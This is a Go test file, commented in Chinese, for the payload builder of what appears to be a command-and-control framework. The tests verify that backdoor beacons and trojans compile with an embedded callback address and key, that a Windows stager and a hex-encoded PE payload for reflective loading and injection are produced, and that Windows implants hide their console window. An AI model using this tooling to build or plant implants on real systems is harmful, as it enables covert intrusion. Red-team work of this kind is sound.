package main

import (
	"context"
	"crypto/sha256"
	"debug/pe"
	"encoding/base64"
	"encoding/hex"
	"encoding/json"
	"os"
	"path/filepath"
	"strings"
	"testing"

	pb "xuantong/sdk/proto"
	"xuantong/sdk/workersdk"
)

// testBeaconSrc 返回后门源码树路径，供需要真实编译的集成用例使用。
//
// 源码树随本仓库提交（beacons/beacon-tcp，含它 replace 的 tcpproto 模块），
// 因此缺省就能跑全量；可用 XT_BEACON_SRC 指向任意 checkout 覆盖，不存在时
// 跳过对应用例，让纯本地的解析/状态测试仍然可跑。
func testBeaconSrc(t *testing.T) string {
	t.Helper()
	dir := strings.TrimSpace(os.Getenv("XT_BEACON_SRC"))
	if dir == "" {
		dir = filepath.Join("beacons", "beacon-tcp")
	}
	if info, err := os.Stat(dir); err != nil || !info.IsDir() {
		t.Skipf("后门源码树不在 %s（可用 XT_BEACON_SRC 指定），跳过编译集成用例", dir)
	}
	return dir
}

// TestBuilderMenuShape 校验：菜单五段齐全、版本正确、能通过 SDK 的自检；
// 工具链不可用时**不整体失败**，而是全禁用 + 可读原因。
func TestBuilderMenuShape(t *testing.T) {
	dir := t.TempDir()
	led := newLedger()
	svc := &service{led: led, sdkConfigPath: filepath.Join(dir, "listener_sdk.json")}
	impl := &lateralService{service: svc}

	// 没配源码树：菜单应当「不可用 + 有原因」，而不是报错。
	svc.builder = newPayloadBuilder(builderConfig{}, "00", "127.0.0.1:27901")
	rsp, err := impl.GetBuilderMenu(context.Background(), &pb.BuilderMenuReq{Os: "linux", Arch: "amd64"})
	if err != nil {
		t.Fatalf("取菜单失败：%v", err)
	}
	if !rsp.GetOk() {
		t.Fatalf("取菜单应当成功（不可用也要返回菜单）：%+v", rsp)
	}
	menu := rsp.GetMenu()
	if err := workersdk.ValidateBuilderMenu(menu); err != nil {
		t.Fatalf("菜单不合规：%v", err)
	}
	if menu.GetAvailable() {
		t.Fatal("没有源码树时菜单应当不可用")
	}
	if menu.GetTargetOs().GetDisabledReason() == "" {
		t.Fatal("不可用时必须给出原因")
	}

	// 配了源码树（真实存在）：菜单应当可用。
	svc.builder = newPayloadBuilder(builderConfig{BeaconSrc: testBeaconSrc(t)}, "00", "127.0.0.1:27901")
	rsp, err = impl.GetBuilderMenu(context.Background(), &pb.BuilderMenuReq{Os: "linux", Arch: "amd64"})
	if err != nil {
		t.Fatalf("取菜单失败：%v", err)
	}
	menu = rsp.GetMenu()
	if err := workersdk.ValidateBuilderMenu(menu); err != nil {
		t.Fatalf("菜单不合规：%v", err)
	}
	if !menu.GetAvailable() {
		t.Fatalf("菜单应当可用：%+v", menu)
	}
}

// TestGeneratePayloadRejectsUnknownKeys 守护：payload / os / arch / 编译选项
// 必须在菜单内，未知值一律拒绝且不产生产物。
func TestGeneratePayloadRejectsUnknownKeys(t *testing.T) {
	dir := t.TempDir()
	led := newLedger()
	svc := &service{led: led, sdkConfigPath: filepath.Join(dir, "listener_sdk.json")}
	impl := &lateralService{service: svc}
	svc.builder = newPayloadBuilder(builderConfig{BeaconSrc: "beacons/beacon-tcp"}, "00", "127.0.0.1:27901")
	ctx := context.Background()

	base := func() *pb.GeneratePayloadReq {
		return &pb.GeneratePayloadReq{
			Payload:    payloadTrojan,
			Os:         "linux",
			Arch:       "amd64",
			Fileworker: "file-1",
			PushGrants: &pb.ArtifactPushGrants{
				BeaconAddr:       "127.0.0.1:27001",
				TrojanCredential: strings.Repeat("ab", 16),
			},
		}
	}
	// 未知的 payload。
	req := base()
	req.Payload = "no-such-payload"
	rsp, err := impl.GeneratePayload(ctx, req)
	if err != nil {
		t.Fatalf("gRPC error 应当为 nil：%v", err)
	}
	if rsp.GetOk() {
		t.Fatal("未知 payload 应当被拒绝")
	}
	// 未知的编译选项。
	req = base()
	req.CompileOptions = []string{"no-such-option"}
	rsp, _ = impl.GeneratePayload(ctx, req)
	if rsp.GetOk() {
		t.Fatal("未知编译选项应当被拒绝")
	}
	// 缺推送凭据：不得回退到本地留存。
	req = base()
	req.PushGrants = nil
	rsp, _ = impl.GeneratePayload(ctx, req)
	if rsp.GetOk() {
		t.Fatal("缺推送凭据应当被拒绝")
	}
	if rsp.GetObjectKey() != "" {
		t.Fatal("被拒绝的生成不应当返回对象 key")
	}
}

// TestCompileLeafInjectsLinkConfig 守护：叶子载荷里必须带上 per-link link_key
// 与链路参数（编译期注入，载荷落到目标机后不依赖旁置配置）。
func TestCompileLeafInjectsLinkConfig(t *testing.T) {
	beaconDir := testBeaconSrc(t)
	work := t.TempDir()
	b := newPayloadBuilder(builderConfig{
		BeaconSrc: beaconDir,
		WorkDir:   work,
	}, strings.Repeat("ab", 32), "127.0.0.1:27901")

	linkID := testLinkID
	linkKey := strings.Repeat("cd", 32)
	leaf := &leafConfig{
		PSK: strings.Repeat("ef", 32),
		Lateral: leafLateralConfig{
			Role:      "leaf",
			LinkID:    linkID,
			LinkKey:   linkKey,
			Transport: "tcp",
			Direction: "bind",
			Address:   "127.0.0.1:45500",
		},
	}
	built, err := b.compile(context.Background(), "linux", "amd64", nil, leaf)
	if err != nil {
		t.Fatalf("编译叶子失败：%v", err)
	}
	defer os.RemoveAll(built.dir)

	if built.sizeBytes <= 0 || built.sha256 == "" {
		t.Fatalf("编译产物元数据不对：%+v", built)
	}
	raw, err := os.ReadFile(built.path)
	if err != nil {
		t.Fatalf("读取编译产物失败：%v", err)
	}
	// 注入的配置（base64）应当在二进制里。
	blob, _ := json.Marshal(leaf)
	if !strings.Contains(string(raw), base64.StdEncoding.EncodeToString(blob)) {
		t.Fatal("编译产物里没有注入的链路配置")
	}
}

// TestCompileTrojanCarriesListenerAddr 守护：常规后门（trojan）的注入配置里
// 必须带 listener_addr。
//
// 注入的配置**优先于**配置文件，缺了 listener_addr 的后门启动即退出（报
// "listener_addr 不能为空"）——一个生成出来就跑不起来的载荷比生成失败更糟。
func TestCompileTrojanCarriesListenerAddr(t *testing.T) {
	beaconDir := testBeaconSrc(t)
	b := newPayloadBuilder(builderConfig{
		BeaconSrc: beaconDir,
		WorkDir:   t.TempDir(),
	}, strings.Repeat("ab", 32), "10.0.0.9:27901")

	built, err := b.compile(context.Background(), "linux", "amd64", nil, &leafConfig{
		PSK:          strings.Repeat("ef", 32),
		ListenerAddr: "10.0.0.9:27901",
	})
	if err != nil {
		t.Fatalf("编译失败：%v", err)
	}
	defer os.RemoveAll(built.dir)

	raw, err := os.ReadFile(built.path)
	if err != nil {
		t.Fatalf("读取产物失败：%v", err)
	}
	blob, _ := json.Marshal(&leafConfig{PSK: strings.Repeat("ef", 32), ListenerAddr: "10.0.0.9:27901"})
	encoded := base64.StdEncoding.EncodeToString(blob)
	if !strings.Contains(string(raw), encoded) {
		t.Fatal("编译产物里没有注入的配置")
	}
	// 反解回 JSON，确认形状与后门模块的 config 结构对得上。
	var decoded map[string]any
	if err := json.Unmarshal(mustDecodeBase64(t, encoded), &decoded); err != nil {
		t.Fatalf("注入的配置不是合法 JSON：%v", err)
	}
	if decoded["listener_addr"] != "10.0.0.9:27901" {
		t.Fatalf("注入配置缺少 listener_addr：%v", decoded)
	}
}

// mustDecodeBase64 解 base64（测试辅助）。
func mustDecodeBase64(t *testing.T, s string) []byte {
	t.Helper()
	b, err := base64.StdEncoding.DecodeString(s)
	if err != nil {
		t.Fatalf("base64 解码失败：%v", err)
	}
	return b
}

// TestGorootOfResolvesSymlink 守护 GOROOT 推导：工具链常被装成
// <root>/bin/go 的软链（/usr/local/bin/go → /usr/local/go/bin/go），
// 不解析软链会把 GOROOT 算错，编译时所有标准库都报 "not in GOROOT"。
func TestGorootOfResolvesSymlink(t *testing.T) {
	root := t.TempDir()
	realBin := filepath.Join(root, "go", "bin")
	if err := os.MkdirAll(realBin, 0o755); err != nil {
		t.Fatal(err)
	}
	realGo := filepath.Join(realBin, "go")
	if err := os.WriteFile(realGo, []byte("#!/bin/sh\n"), 0o755); err != nil {
		t.Fatal(err)
	}
	// 直接路径：<root>/go/bin/go → <root>/go。
	if got := gorootOf(realGo); got != filepath.Join(root, "go") {
		t.Fatalf("GOROOT 推导不符：want=%q got=%q", filepath.Join(root, "go"), got)
	}
	// 软链路径：<root>/bin/go → <root>/go/bin/go 必须推导到 <root>/go，
	// 而不是软链所在的 <root>。
	linkDir := filepath.Join(root, "bin")
	if err := os.MkdirAll(linkDir, 0o755); err != nil {
		t.Fatal(err)
	}
	link := filepath.Join(linkDir, "go")
	if err := os.Symlink(realGo, link); err != nil {
		// Windows 上创建符号链接需要特权；这是平台能力限制，不是产品缺陷。
		t.Skipf("当前环境不支持创建符号链接，跳过软链用例：%v", err)
	}
	if got := gorootOf(link); got != filepath.Join(root, "go") {
		t.Fatalf("软链的 GOROOT 推导未解析符号链接：want=%q got=%q",
			filepath.Join(root, "go"), got)
	}
}

// TestBuildStagerPayloadCompilesWindows 校验 payload 下载服务的载荷真的能编出来：
// windows/amd64 PE，且产物元数据（文件名 / 大小 / sha256）自洽。
func TestBuildStagerPayloadCompilesWindows(t *testing.T) {
	b := newPayloadBuilder(
		builderConfig{BeaconSrc: testBeaconSrc(t)},
		strings.Repeat("ab", 32),
		"203.0.113.10:27010",
	)
	payload, err := b.buildStagerPayload(context.Background())
	if err != nil {
		t.Fatalf("编译下载服务载荷失败：%v", err)
	}
	if len(payload.data) < 1024 || payload.data[0] != 'M' || payload.data[1] != 'Z' {
		t.Fatalf("产物不是 PE：len=%d", len(payload.data))
	}
	if payload.filename != "xt-beacon-windows-amd64.exe" {
		t.Fatalf("产物文件名不符：%q", payload.filename)
	}
	if payload.sizeBytes != int64(len(payload.data)) || payload.sha256 == "" {
		t.Fatalf("产物元数据不自洽：%+v", payload)
	}
}

// TestBuildStagerPayloadRequiresListenerAddr 校验没有回连地址时明确报错
// （载荷编出来也连不上，不如在编译前就说清楚）。
func TestBuildStagerPayloadRequiresListenerAddr(t *testing.T) {
	b := newPayloadBuilder(builderConfig{BeaconSrc: testBeaconSrc(t)}, "00", "")
	if _, err := b.buildStagerPayload(context.Background()); err == nil ||
		!strings.Contains(err.Error(), "public_addr") {
		t.Fatalf("缺少回连地址时应当报错：%v", err)
	}
}

// TestCompileEnvFillsMissingSystemdDirs 守护 systemd 缺省环境下的编译：
// 服务单元不透传 HOME / XDG_CACHE_HOME，Go 工具链会因找不到 build cache 直接
// 失败（实机踩到）。compileEnv 必须给 GOCACHE / GOPATH / HOME 补上工作目录内
// 的可写路径。
func TestCompileEnvFillsMissingSystemdDirs(t *testing.T) {
	work := t.TempDir()
	b := newPayloadBuilder(builderConfig{BeaconSrc: "beacons/beacon-tcp", WorkDir: work}, "00", "")
	t.Setenv("GOCACHE", "")
	t.Setenv("GOPATH", "")
	t.Setenv("HOME", "")
	t.Setenv("XDG_CACHE_HOME", "")

	env := b.compileEnv()
	if got, want := envLast(env, "GOCACHE"), filepath.Join(work, "gocache"); got != want {
		t.Fatalf("GOCACHE 未补到工作目录：want=%q got=%q", want, got)
	}
	if got, want := envLast(env, "GOPATH"), filepath.Join(work, "gopath"); got != want {
		t.Fatalf("GOPATH 未补到工作目录：want=%q got=%q", want, got)
	}
	if got, want := envLast(env, "HOME"), filepath.Join(work, "home"); got != want {
		t.Fatalf("HOME 未补到工作目录：want=%q got=%q", want, got)
	}
	if got := envLast(env, "XDG_CACHE_HOME"); !strings.HasPrefix(got, filepath.Join(work, "home")) {
		t.Fatalf("XDG_CACHE_HOME 未补到工作目录：%q", got)
	}
}

// TestCompileEnvKeepsExplicitDirs 校验显式配置不被覆盖。
func TestCompileEnvKeepsExplicitDirs(t *testing.T) {
	b := newPayloadBuilder(builderConfig{BeaconSrc: "beacons/beacon-tcp", WorkDir: t.TempDir()}, "00", "")
	t.Setenv("GOCACHE", "/custom/cache")
	t.Setenv("GOPATH", "/custom/gopath")
	t.Setenv("HOME", "/custom/home")
	t.Setenv("XDG_CACHE_HOME", "")

	env := b.compileEnv()
	if got := envLast(env, "GOCACHE"); got != "/custom/cache" {
		t.Fatalf("显式 GOCACHE 被覆盖：%q", got)
	}
	if got := envLast(env, "GOPATH"); got != "/custom/gopath" {
		t.Fatalf("显式 GOPATH 被覆盖：%q", got)
	}
	if got := envLast(env, "HOME"); got != "/custom/home" {
		t.Fatalf("显式 HOME 被覆盖：%q", got)
	}
	if got := envLast(env, "XDG_CACHE_HOME"); got != "" {
		t.Fatalf("HOME 已存在时不应再补 XDG_CACHE_HOME：%q", got)
	}
}

// envLast 返回环境变量切片里某个键最后一次出现的值（exec 以最后一次为准）。
func envLast(env []string, key string) string {
	prefix := key + "="
	value := ""
	for _, kv := range env {
		if strings.HasPrefix(kv, prefix) {
			value = strings.TrimPrefix(kv, prefix)
		}
	}
	return value
}

// findPayloadOption 在载荷生成段里按 value 找选项（含被禁用的）。
func findPayloadOption(section *pb.BuilderSection, value string) *pb.BuilderOption {
	if section == nil {
		return nil
	}
	for _, opt := range section.GetOptions() {
		if opt.GetValue() == value {
			return opt
		}
	}
	return nil
}

// TestBuilderMenuShellcodeOption 校验注入/克隆载荷（windows_shellcode）的菜单口径：
// 仅 windows/amd64 目标可用；其它目标置灰且给出可读原因。
func TestBuilderMenuShellcodeOption(t *testing.T) {
	b := newPayloadBuilder(builderConfig{
		BeaconSrc: testBeaconSrc(t),
		WorkDir:   t.TempDir(),
	}, strings.Repeat("ab", 32), "10.0.0.9:27901")

	win, err := b.menu("windows", "amd64")
	if err != nil {
		t.Fatalf("取 windows 菜单失败：%v", err)
	}
	if err := workersdk.ValidateBuilderMenu(win); err != nil {
		t.Fatalf("windows 菜单不合规：%v", err)
	}
	opt := findPayloadOption(win.GetPayloadGeneration(), payloadWindowsShellcode)
	if opt == nil {
		t.Fatalf("菜单里没有 %s 选项", payloadWindowsShellcode)
	}
	if !opt.GetEnabled() {
		t.Fatalf("windows/amd64 目标必须启用注入载荷：%+v", opt)
	}

	linuxMenu, err := b.menu("linux", "amd64")
	if err != nil {
		t.Fatalf("取 linux 菜单失败：%v", err)
	}
	if err := workersdk.ValidateBuilderMenu(linuxMenu); err != nil {
		t.Fatalf("linux 菜单不合规：%v", err)
	}
	opt = findPayloadOption(linuxMenu.GetPayloadGeneration(), payloadWindowsShellcode)
	if opt == nil {
		t.Fatalf("菜单里没有 %s 选项", payloadWindowsShellcode)
	}
	if opt.GetEnabled() {
		t.Fatal("非 windows/amd64 目标不应启用注入载荷")
	}
	if opt.GetDisabledReason() == "" {
		t.Fatal("置灰的选项必须给出可读原因")
	}
}

// TestGenerateWindowsShellcodeRejects 校验注入载荷生成在编译前的前置校验：
// 目标平台不符、缺常驻推送凭据、缺回连地址都必须直接拒绝（不产生编译产物）。
func TestGenerateWindowsShellcodeRejects(t *testing.T) {
	dir := t.TempDir()
	led := newLedger()
	svc := &service{led: led, sdkConfigPath: filepath.Join(dir, "listener_sdk.json")}
	impl := &lateralService{service: svc}
	ctx := context.Background()

	base := func() *pb.GeneratePayloadReq {
		return &pb.GeneratePayloadReq{
			Payload: payloadWindowsShellcode, Os: "windows", Arch: "amd64",
			Fileworker: "file-1",
			PushGrants: &pb.ArtifactPushGrants{
				BeaconAddr:          "127.0.0.1:27001",
				TrojanCredential:    strings.Repeat("ab", 16),
				ShellcodeCredential: strings.Repeat("cd", 16),
			},
		}
	}

	// 目标平台不符：载荷菜单项在 linux 上不可用，应在菜单校验阶段被拒。
	svc.builder = newPayloadBuilder(builderConfig{
		BeaconSrc: testBeaconSrc(t), WorkDir: t.TempDir(),
	}, strings.Repeat("ab", 32), "10.0.0.9:27901")
	req := base()
	req.Os = "linux"
	rsp, err := impl.GeneratePayload(ctx, req)
	if err != nil {
		t.Fatalf("gRPC error 应当为 nil：%v", err)
	}
	if rsp.GetOk() {
		t.Fatal("linux 目标不应生成 windows 注入载荷")
	}
	if !strings.Contains(rsp.GetMessage(), payloadWindowsShellcode) {
		t.Fatalf("拒绝原因应指明载荷类型：%q", rsp.GetMessage())
	}

	// 缺常驻推送凭据：注入依赖那一份对象，必须拒绝。
	req = base()
	req.PushGrants.ShellcodeCredential = ""
	rsp, _ = impl.GeneratePayload(ctx, req)
	if rsp.GetOk() {
		t.Fatal("缺 shellcode 推送凭据应当被拒绝")
	}
	if !strings.Contains(rsp.GetMessage(), "shellcode_credential") {
		t.Fatalf("拒绝原因应指明缺少的凭据：%q", rsp.GetMessage())
	}

	// 缺回连地址：注入实例连不上监听器，编译前就该拒绝。
	svc.builder = newPayloadBuilder(builderConfig{
		BeaconSrc: testBeaconSrc(t), WorkDir: t.TempDir(),
	}, strings.Repeat("ab", 32), "")
	rsp, _ = impl.GeneratePayload(ctx, base())
	if rsp.GetOk() {
		t.Fatal("缺回连地址应当被拒绝")
	}
	if !strings.Contains(rsp.GetMessage(), "public_addr") {
		t.Fatalf("拒绝原因应指明回连地址：%q", rsp.GetMessage())
	}
}

// TestBuildWindowsShellcodeProducesHex 校验注入载荷的真实生成链路：
// 编译 windows/amd64 后门（内嵌回连地址/PSK/独立 beacon_id）→ 整份 PE 映像转
// hex 文本（后门取件时按 sha256 校验、解码后按 PE 反射加载的就是这份数据）。
//
// 需要后门源码树与 Go 工具链，缺一即跳过；-short 模式也跳过（真实编译较慢）。
func TestBuildWindowsShellcodeProducesHex(t *testing.T) {
	if testing.Short() {
		t.Skip("-short 模式跳过真实编译/转换用例")
	}
	b := newPayloadBuilder(builderConfig{
		BeaconSrc: testBeaconSrc(t),
		WorkDir:   t.TempDir(),
	}, strings.Repeat("ab", 32), "10.0.0.9:27901")
	beaconID := strings.Repeat("12", 16)
	leaf := &leafConfig{
		PSK:          strings.Repeat("ef", 32),
		ListenerAddr: "10.0.0.9:27901",
		BeaconID:     beaconID,
	}
	built, err := b.compile(context.Background(), "windows", "amd64", []string{compileTrimpath}, leaf)
	if err != nil {
		t.Fatalf("编译 windows 后门失败：%v", err)
	}
	defer os.RemoveAll(built.dir)

	// 注入的配置里必须带独立 beacon_id：否则注入实例与在跑后门同 id。
	raw, err := os.ReadFile(built.path)
	if err != nil {
		t.Fatalf("读取编译产物失败：%v", err)
	}
	blob, _ := json.Marshal(leaf)
	if !strings.Contains(string(raw), base64.StdEncoding.EncodeToString(blob)) {
		t.Fatal("编译产物里没有注入的配置（beacon_id / listener_addr）")
	}

	sc, err := buildWindowsShellcode(built.path)
	if err != nil {
		t.Fatalf("生成注入载荷失败：%v", err)
	}
	if !strings.HasSuffix(sc.filename, ".hex") {
		t.Fatalf("产物文件名不符：%q", sc.filename)
	}
	if sc.sizeBytes != int64(len(sc.data)) || sc.sizeBytes < 1024 {
		t.Fatalf("产物大小不自洽：sizeBytes=%d len(data)=%d", sc.sizeBytes, len(sc.data))
	}
	sum := sha256.Sum256(sc.data)
	if hex.EncodeToString(sum[:]) != sc.sha256 {
		t.Fatal("产物 sha256 与内容不一致")
	}
	decoded, err := hex.DecodeString(string(sc.data))
	if err != nil || len(decoded) == 0 {
		t.Fatalf("产物不是合法 hex 文本：%v len=%d", err, len(decoded))
	}
	// 注入载荷是整份 PE 映像的 hex 文本：解码后必须是 MZ 开头。
	if len(decoded) < 2 || decoded[0] != 'M' || decoded[1] != 'Z' {
		t.Fatal("注入载荷解码后不是 PE 映像（MZ 头缺失）")
	}
	if !strings.Contains(string(decoded), base64.StdEncoding.EncodeToString(blob)) {
		t.Fatal("注入载荷里没有编译期配置")
	}
}

// TestBuildLDFlagsWindowsGUI 守护：Windows 目标默认使用 GUI 子系统（无控制台
// 黑窗），只有显式勾选 console 调试选项时才保留控制台；Linux 目标不受影响。
func TestBuildLDFlagsWindowsGUI(t *testing.T) {
	cases := []struct {
		name    string
		target  string
		options []string
		wantGUI bool
	}{
		{"windows 默认", "windows", nil, true},
		{"windows trimpath", "windows", []string{compileTrimpath}, true},
		{"windows win7", "windows", []string{compileTrimpath, compileWin7}, true},
		{"windows 控制台调试", "windows", []string{compileConsole}, false},
		{"linux", "linux", nil, false},
	}
	for _, c := range cases {
		flags := buildLDFlags(c.target, c.options)
		if !strings.Contains(flags, "-s -w") {
			t.Fatalf("%s：缺少 -s -w：%q", c.name, flags)
		}
		if got := strings.Contains(flags, "-H=windowsgui"); got != c.wantGUI {
			t.Fatalf("%s：-H=windowsgui 存在性=%v，期望 %v（flags=%q）", c.name, got, c.wantGUI, flags)
		}
	}
}

// TestCompileWindowsSubsystem 守护端到端效果：编译出来的 Windows PE 子系统
// 必须是 GUI(2)——系统不会给进程创建控制台窗口；显式 console 选项时才是
// 控制台(3)。这是“后门不再弹黑窗”的根因验证。
func TestCompileWindowsSubsystem(t *testing.T) {
	if testing.Short() {
		t.Skip("-short 模式跳过真实编译用例")
	}
	b := newPayloadBuilder(builderConfig{
		BeaconSrc: testBeaconSrc(t),
		WorkDir:   t.TempDir(),
	}, "00", "127.0.0.1:27001")

	built, err := b.compile(context.Background(), "windows", "amd64", []string{compileTrimpath}, nil)
	if err != nil {
		t.Fatalf("编译 windows 后门失败：%v", err)
	}
	defer os.RemoveAll(built.dir)
	if sub := peSubsystem(t, built.path); sub != peSubsystemWindowsGUI {
		t.Fatalf("默认 windows 产物子系统=%d，期望 GUI=%d（否则会出现黑色控制台窗口）",
			sub, peSubsystemWindowsGUI)
	}

	builtConsole, err := b.compile(context.Background(), "windows", "amd64",
		[]string{compileTrimpath, compileConsole}, nil)
	if err != nil {
		t.Fatalf("编译 windows 控制台调试版失败：%v", err)
	}
	defer os.RemoveAll(builtConsole.dir)
	if sub := peSubsystem(t, builtConsole.path); sub != peSubsystemWindowsCUI {
		t.Fatalf("console 调试版子系统=%d，期望控制台=%d", sub, peSubsystemWindowsCUI)
	}
}

// PE 子系统常量（IMAGE_SUBSYSTEM_*）。
const (
	peSubsystemWindowsGUI = 2
	peSubsystemWindowsCUI = 3
)

// peSubsystem 读取 PE 可选头里的 Subsystem 字段。
func peSubsystem(t *testing.T, path string) uint16 {
	t.Helper()
	f, err := pe.Open(path)
	if err != nil {
		t.Fatalf("打开 PE 失败（%s）：%v", path, err)
	}
	defer f.Close()
	switch oh := f.OptionalHeader.(type) {
	case *pe.OptionalHeader64:
		return oh.Subsystem
	case *pe.OptionalHeader32:
		return oh.Subsystem
	default:
		t.Fatalf("未知的可选头类型：%T", f.OptionalHeader)
		return 0
	}
}

// TestBuilderMenuConsoleOption 守护：console 调试选项出现在 Windows 目标的编译
// 选项里（默认不选），Linux 目标置灰并给出原因。
func TestBuilderMenuConsoleOption(t *testing.T) {
	b := newPayloadBuilder(builderConfig{}, "", "127.0.0.1:27901")
	if ok, _ := b.available(); !ok {
		t.Skip("本机没有可用的 Go 工具链，跳过菜单用例")
	}
	menu, err := b.menu("windows", "amd64")
	if err != nil {
		t.Fatalf("组装 Windows 菜单失败：%v", err)
	}
	if err := workersdk.ValidateBuilderMenu(menu); err != nil {
		t.Fatalf("Windows 菜单不合规：%v", err)
	}
	opt := findMenuOption(menu.GetCompileOptions(), compileConsole)
	if opt == nil || !opt.GetEnabled() || opt.GetDefaultSelected() {
		t.Fatalf("Windows 菜单里的 console 选项状态不对：%+v", opt)
	}

	menu, err = b.menu("linux", "amd64")
	if err != nil {
		t.Fatalf("组装 Linux 菜单失败：%v", err)
	}
	if err := workersdk.ValidateBuilderMenu(menu); err != nil {
		t.Fatalf("Linux 菜单不合规：%v", err)
	}
	opt = findMenuOption(menu.GetCompileOptions(), compileConsole)
	if opt == nil || opt.GetEnabled() || opt.GetDisabledReason() == "" {
		t.Fatalf("Linux 菜单里的 console 选项应置灰并给出原因：%+v", opt)
	}
}

// findMenuOption 在菜单段里按 value 找选项，找不到返回 nil。
func findMenuOption(section *pb.BuilderSection, value string) *pb.BuilderOption {
	if section == nil {
		return nil
	}
	for _, opt := range section.GetOptions() {
		if opt.GetValue() == value {
			return opt
		}
	}
	return nil
}
